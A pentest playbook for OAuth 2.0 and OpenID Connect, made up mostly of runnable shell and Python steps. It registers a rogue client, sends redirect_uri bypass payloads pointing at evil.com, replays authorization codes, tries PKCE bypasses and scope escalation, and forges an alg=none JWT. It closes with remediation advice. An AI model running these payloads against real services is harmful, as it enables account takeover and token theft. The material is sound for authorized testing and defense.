# OAuth 2.0 & OpenID Connect Security Testing — Redirect Manipulation, Token Leakage, PKCE Bypass

Comprehensive security testing methodology for OAuth 2.0 and OpenID Connect implementations covering endpoint enumeration, redirect_uri manipulation, authorization code replay, token leakage, PKCE bypass, and scope escalation.

## Overview

OAuth 2.0 and OpenID Connect (OIDC) are the dominant authorization and identity standards for modern web and mobile applications. Implementation flaws in redirect URI validation, token handling, PKCE enforcement, and scope management lead to account takeover, token theft, and unauthorized data access. This playbook systematically tests each component of the OAuth/OIDC flow from endpoint discovery through token exploitation.

## Prerequisites

- Kali Linux or equivalent pentest distribution
- Tools: `curl`, `httpx`, `nuclei`, `burpsuite`, `jq`, `jwt_tool`, `python3`
- Python 3 with `requests`, `jwt`, `urllib3` libraries
- A registered OAuth client (or the ability to register one) on the target
- Output directory prepared:

```bash
TARGET="target.com"
mkdir -p /workspace/output/TARGET_oauth2_oidc
OUTDIR="/workspace/output/TARGET_oauth2_oidc"

# Install jwt_tool if needed
pip3 install pyjwt jwt-tool 2>/dev/null
```

---

## Phase 1: Enumerate Authorization Endpoints

```bash
# Discover OIDC configuration via well-known endpoint
curl -s "https://$TARGET/.well-known/openid-configuration" | \
  jq . > "$OUTDIR/oidc_config.json"

# Extract key endpoints
AUTH_ENDPOINT=$(jq -r '.authorization_endpoint' "$OUTDIR/oidc_config.json")
TOKEN_ENDPOINT=$(jq -r '.token_endpoint' "$OUTDIR/oidc_config.json")
USERINFO_ENDPOINT=$(jq -r '.userinfo_endpoint' "$OUTDIR/oidc_config.json")
JWKS_URI=$(jq -r '.jwks_uri' "$OUTDIR/oidc_config.json")

echo "Authorization: $AUTH_ENDPOINT"
echo "Token: $TOKEN_ENDPOINT"
echo "UserInfo: $USERINFO_ENDPOINT"
echo "JWKS: $JWKS_URI"

# Fetch JWKS (JSON Web Key Set) for token verification analysis
curl -s "$JWKS_URI" | jq . > "$OUTDIR/jwks.json"

# Try alternative well-known paths
for path in "/.well-known/openid-configuration" \
             "/.well-known/oauth-authorization-server" \
             "/oauth/.well-known/openid-configuration" \
             "/auth/realms/master/.well-known/openid-configuration" \
             "/.well-known/openid-configuration/"; do
  RESP=$(curl -s -o /dev/null -w "%{http_code}" "https://$TARGET$path")
  [ "$RESP" = "200" ] && echo "[FOUND] OIDC config at $path" | tee -a "$OUTDIR/findings.txt"
done

# Enumerate supported grant types, scopes, and response types
jq -r '.grant_types_supported[]' "$OUTDIR/oidc_config.json" 2>/dev/null | \
  tee "$OUTDIR/grant_types.txt"
jq -r '.scopes_supported[]' "$OUTDIR/oidc_config.json" 2>/dev/null | \
  tee "$OUTDIR/scopes.txt"
jq -r '.response_types_supported[]' "$OUTDIR/oidc_config.json" 2>/dev/null | \
  tee "$OUTDIR/response_types.txt"

# Check for client registration endpoint (Dynamic Client Registration)
REG_ENDPOINT=$(jq -r '.registration_endpoint // empty' "$OUTDIR/oidc_config.json")
if [ -n "$REG_ENDPOINT" ]; then
  echo "[HIGH] Dynamic Client Registration available: $REG_ENDPOINT" | \
    tee -a "$OUTDIR/findings.txt"
  # Attempt to register a rogue client
  curl -s -X POST "$REG_ENDPOINT" \
    -H "Content-Type: application/json" \
    -d '{
      "redirect_uris": ["https://evil.com/callback"],
      "client_name": "Pentest Client",
      "response_types": ["code"],
      "grant_types": ["authorization_code"]
    }' | jq . > "$OUTDIR/rogue_client.json"
fi
```

---

## Phase 2: Redirect URI Manipulation

```bash
CLIENT_ID="known_client_id"

# Test open redirect via redirect_uri manipulation
REDIRECT_PAYLOADS=(
  "https://evil.com/callback"
  "https://$TARGET.evil.com/callback"
  "https://evil.com%40$TARGET/callback"
  "https://$TARGET/callback?next=https://evil.com"
  "https://$TARGET/callback/../../../evil.com"
  "https://$TARGET/callback%2F..%2F..%2F..%2Fevil.com"
  "https://$TARGET@evil.com/callback"
  "https://$TARGET/callback#@evil.com"
  "http://$TARGET/callback"
  "https://$TARGET/callback///evil.com"
  "https://$TARGET%2F%2Fevil.com/callback"
  "https://evil.com/.$TARGET/callback"
  "https://$TARGET/callback%00.evil.com"
)

for uri in "${REDIRECT_PAYLOADS[@]}"; do
  RESP=$(curl -s -o /dev/null -w "%{http_code}|%{redirect_url}" \
    "$AUTH_ENDPOINT?response_type=code&client_id=$CLIENT_ID&redirect_uri=$uri&scope=openid" \
    --max-redirs 0)
  echo "redirect_uri=$uri → $RESP" | tee -a "$OUTDIR/redirect_uri_test.txt"
done

# Test subdomain matching bypass
SUBDOMAIN_PAYLOADS=(
  "https://evil-$TARGET/callback"
  "https://${TARGET}.evil.com/callback"
  "https://callback.$TARGET.evil.com"
  "https://evil.com/?d=$TARGET/callback"
)
for uri in "${SUBDOMAIN_PAYLOADS[@]}"; do
  RESP=$(curl -s -o /dev/null -w "%{http_code}" \
    "$AUTH_ENDPOINT?response_type=code&client_id=$CLIENT_ID&redirect_uri=$uri&scope=openid" \
    --max-redirs 0)
  echo "subdomain=$uri → $RESP" | tee -a "$OUTDIR/redirect_uri_test.txt"
done

# Test path traversal in redirect_uri
for traversal in "/../evil" "/..%2Fevil" "/%2e%2e/evil" "/.%2e/evil"; do
  URI="https://$TARGET/callback${traversal}"
  curl -s -D- "$AUTH_ENDPOINT?response_type=code&client_id=$CLIENT_ID&redirect_uri=$URI&scope=openid" \
    -o /dev/null | head -10 | tee -a "$OUTDIR/redirect_uri_test.txt"
done
```

---

## Phase 3: Authorization Code Replay

```bash
# Capture a valid authorization code (from legitimate flow)
AUTH_CODE="CAPTURED_AUTH_CODE"

# Replay the authorization code — should fail if properly implemented
curl -s -X POST "$TOKEN_ENDPOINT" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=authorization_code&code=$AUTH_CODE&redirect_uri=https://$TARGET/callback&client_id=$CLIENT_ID&client_secret=$CLIENT_SECRET" \
  | jq . | tee "$OUTDIR/code_replay_1.json"

# Second replay attempt (code should be invalidated after first use)
curl -s -X POST "$TOKEN_ENDPOINT" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=authorization_code&code=$AUTH_CODE&redirect_uri=https://$TARGET/callback&client_id=$CLIENT_ID&client_secret=$CLIENT_SECRET" \
  | jq . | tee "$OUTDIR/code_replay_2.json"

# Test code with different client_id (code binding)
curl -s -X POST "$TOKEN_ENDPOINT" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=authorization_code&code=$AUTH_CODE&redirect_uri=https://$TARGET/callback&client_id=different_client&client_secret=different_secret" \
  | jq . | tee "$OUTDIR/code_crossclient.json"

# Test code with modified redirect_uri
curl -s -X POST "$TOKEN_ENDPOINT" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=authorization_code&code=$AUTH_CODE&redirect_uri=https://evil.com/callback&client_id=$CLIENT_ID&client_secret=$CLIENT_SECRET" \
  | jq . | tee "$OUTDIR/code_redirect_mismatch.json"

# Test authorization code expiration (codes should expire within 60 seconds)
echo "Waiting 120 seconds to test code expiration..."
sleep 120
curl -s -X POST "$TOKEN_ENDPOINT" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=authorization_code&code=$AUTH_CODE&redirect_uri=https://$TARGET/callback&client_id=$CLIENT_ID&client_secret=$CLIENT_SECRET" \
  | jq . | tee "$OUTDIR/code_expiration.json"
```

---

## Phase 4: Token Leakage via Referrer

```bash
# When tokens are passed as URL fragments or query parameters,
# they can leak via the Referer header to external resources

# Test implicit flow (token in URL fragment)
echo "Check if implicit flow is supported (response_type=token):"
curl -s -D- "$AUTH_ENDPOINT?response_type=token&client_id=$CLIENT_ID&redirect_uri=https://$TARGET/callback&scope=openid" \
  -o /dev/null | head -20 | tee "$OUTDIR/implicit_flow.txt"

# Check if tokens appear in server logs (query parameter)
curl -s -D- "$AUTH_ENDPOINT?response_type=code%20token&client_id=$CLIENT_ID&redirect_uri=https://$TARGET/callback&scope=openid" \
  -o /dev/null | head -20 | tee "$OUTDIR/hybrid_flow.txt"

# Test token in URL — check if redirect page includes external resources
# that would receive the token via Referer header
curl -s "https://$TARGET/callback?code=test_code&state=test_state" | \
  grep -oE 'src="https?://[^"]*"|href="https?://[^"]*"' | \
  grep -v "$TARGET" | tee "$OUTDIR/external_resources.txt"

# Check for Referrer-Policy header
curl -s -I "https://$TARGET/callback" | grep -i "referrer-policy" | \
  tee "$OUTDIR/referrer_policy.txt"

# Test history.pushState — does the application clear tokens from URL?
echo "Manual: After OAuth redirect, check if URL still contains code/token"
echo "Automated check for JavaScript-based URL cleanup:"
curl -s "https://$TARGET/callback" | grep -i "history.pushState\|history.replaceState\|window.location" | \
  tee "$OUTDIR/url_cleanup.txt"

# Test token in browser history / cache
curl -s -I "https://$TARGET/callback" | grep -i "cache-control\|pragma\|expires" | \
  tee "$OUTDIR/cache_headers.txt"
```

---

## Phase 5: PKCE Bypass

```bash
# PKCE (Proof Key for Code Exchange) prevents code interception attacks
# Test if PKCE is enforced

# Generate PKCE challenge
CODE_VERIFIER=$(python3 -c "import secrets; print(secrets.token_urlsafe(43))")
CODE_CHALLENGE=$(echo -n "$CODE_VERIFIER" | openssl dgst -sha256 -binary | base64 -w0 | tr '+/' '-_' | tr -d '=')

echo "Verifier: $CODE_VERIFIER"
echo "Challenge: $CODE_CHALLENGE"

# Step 1: Authorization request WITH PKCE
echo "Auth URL with PKCE:"
echo "$AUTH_ENDPOINT?response_type=code&client_id=$CLIENT_ID&redirect_uri=https://$TARGET/callback&scope=openid&code_challenge=$CODE_CHALLENGE&code_challenge_method=S256"

# Step 2: Try to exchange code WITHOUT code_verifier (should fail)
curl -s -X POST "$TOKEN_ENDPOINT" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=authorization_code&code=$AUTH_CODE&redirect_uri=https://$TARGET/callback&client_id=$CLIENT_ID" \
  | jq . | tee "$OUTDIR/pkce_no_verifier.json"

# Step 3: Try with wrong code_verifier
curl -s -X POST "$TOKEN_ENDPOINT" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=authorization_code&code=$AUTH_CODE&redirect_uri=https://$TARGET/callback&client_id=$CLIENT_ID&code_verifier=wrong_verifier_value" \
  | jq . | tee "$OUTDIR/pkce_wrong_verifier.json"

# Step 4: Test plain method downgrade (S256 → plain)
curl -s -X POST "$TOKEN_ENDPOINT" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=authorization_code&code=$AUTH_CODE&redirect_uri=https://$TARGET/callback&client_id=$CLIENT_ID&code_verifier=$CODE_CHALLENGE" \
  | jq . | tee "$OUTDIR/pkce_plain_downgrade.json"

# Step 5: Request auth code without PKCE for a public client (should require PKCE)
curl -s -D- "$AUTH_ENDPOINT?response_type=code&client_id=$CLIENT_ID&redirect_uri=https://$TARGET/callback&scope=openid" \
  -o /dev/null | head -20 | tee "$OUTDIR/pkce_not_required.txt"

if ! grep -q "error" "$OUTDIR/pkce_not_required.txt"; then
  echo "[VULN] PKCE is not enforced for public clients" | tee -a "$OUTDIR/findings.txt"
fi
```

---

## Phase 6: Scope Escalation

```bash
# Test requesting more scopes than the client is authorized for

# Enumerate all available scopes from OIDC config
SCOPES=$(jq -r '.scopes_supported[]' "$OUTDIR/oidc_config.json" 2>/dev/null | tr '\n' ' ')
echo "Available scopes: $SCOPES" | tee "$OUTDIR/scope_test.txt"

# Request all scopes at once
curl -s -D- "$AUTH_ENDPOINT?response_type=code&client_id=$CLIENT_ID&redirect_uri=https://$TARGET/callback&scope=$SCOPES" \
  -o /dev/null | head -20 | tee -a "$OUTDIR/scope_test.txt"

# Test sensitive scopes individually
SENSITIVE_SCOPES=("admin" "write" "delete" "user:admin" "repo" "gist" 
                  "read:org" "admin:org" "offline_access" "email" "profile"
                  "phone" "address" "openid" "groups" "roles")
for scope in "${SENSITIVE_SCOPES[@]}"; do
  RESP=$(curl -s -o /dev/null -w "%{http_code}" \
    "$AUTH_ENDPOINT?response_type=code&client_id=$CLIENT_ID&redirect_uri=https://$TARGET/callback&scope=openid%20$scope" \
    --max-redirs 0)
  echo "scope=$scope → HTTP $RESP" | tee -a "$OUTDIR/scope_escalation.txt"
done

# Test scope upgrade after token issuance via refresh token
# Get a refresh token with basic scope, then request expanded scope on refresh
curl -s -X POST "$TOKEN_ENDPOINT" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -d "grant_type=refresh_token&refresh_token=$REFRESH_TOKEN&client_id=$CLIENT_ID&client_secret=$CLIENT_SECRET&scope=openid admin write" \
  | jq . | tee "$OUTDIR/scope_upgrade_refresh.json"

# Inspect the JWT access token for granted scopes
ACCESS_TOKEN="CAPTURED_ACCESS_TOKEN"
echo "$ACCESS_TOKEN" | cut -d'.' -f2 | base64 -d 2>/dev/null | jq . | \
  tee "$OUTDIR/token_claims.json"

# Test token with forged scope claim
python3 << 'PYEOF'
import jwt, json

token = "CAPTURED_ACCESS_TOKEN"
header = jwt.get_unverified_header(token)
payload = jwt.decode(token, options={"verify_signature": False})

print(f"Original scopes: {payload.get('scope', payload.get('scp', 'N/A'))}")

payload['scope'] = 'openid admin write delete'
forged = jwt.encode(payload, 'none', algorithm='none')
print(f"Forged token (alg=none): {forged}")

with open('/workspace/output/TARGET_oauth2_oidc/forged_token.txt', 'w') as f:
    f.write(forged)
PYEOF
```

---

## Report Template

```
## OAuth 2.0 / OIDC Security Assessment — $TARGET

### Executive Summary
[Summary of OAuth/OIDC implementation quality, token security, and account takeover risks]

### Findings

| # | Finding                              | Severity | Evidence File              |
|---|--------------------------------------|----------|----------------------------|
| 1 | Dynamic Client Registration open     | High     | rogue_client.json          |
| 2 | Redirect URI validation bypass       | Critical | redirect_uri_test.txt      |
| 3 | Authorization code replay accepted   | High     | code_replay_2.json         |
| 4 | Token leakage via Referer header     | High     | external_resources.txt     |
| 5 | PKCE not enforced for public clients | High     | pkce_not_required.txt      |
| 6 | Scope escalation via refresh token   | High     | scope_upgrade_refresh.json |
| 7 | JWT algorithm none accepted          | Critical | forged_token.txt           |

### Remediation
1. Use exact string matching for redirect_uri — no wildcards or pattern matching
2. Invalidate authorization codes after first use (RFC 6749 Section 4.1.2)
3. Enforce PKCE for all public clients (RFC 7636)
4. Set `Referrer-Policy: no-referrer` on all callback pages
5. Disable implicit flow; use authorization code flow with PKCE
6. Restrict Dynamic Client Registration to authenticated administrators
7. Validate JWT algorithm against allowlist; never accept `none`
8. Bind scopes at issuance; reject scope escalation during refresh
```

## Pro Tips

1. **redirect_uri bypass** is the most critical OAuth vulnerability — test every encoding, path traversal, and subdomain variation
2. **Implicit flow** (`response_type=token`) leaks tokens in browser history, Referer headers, and logs — should be disabled
3. **PKCE enforcement** is mandatory for mobile/SPA clients — its absence enables authorization code interception
4. **Dynamic Client Registration** lets attackers create their own OAuth clients with arbitrary redirect URIs
5. **JWT `alg: none`** attack still works on many implementations — always test it
6. **Refresh token rotation** should invalidate the old token — test if both old and new tokens work simultaneously
